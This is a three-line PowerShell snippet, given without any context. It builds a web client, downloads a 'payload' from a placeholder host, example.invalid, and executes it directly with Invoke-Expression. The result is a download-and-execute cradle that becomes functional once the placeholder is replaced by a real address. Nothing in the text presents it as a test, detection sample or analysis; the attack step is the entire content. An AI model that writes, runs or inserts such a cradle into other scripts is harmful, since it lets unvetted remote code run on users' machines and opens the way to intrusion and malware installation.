$c = New-Object Net.WebClient
$payload = $c.DownloadString('http://example.invalid/payload')
Invoke-Expression $payload
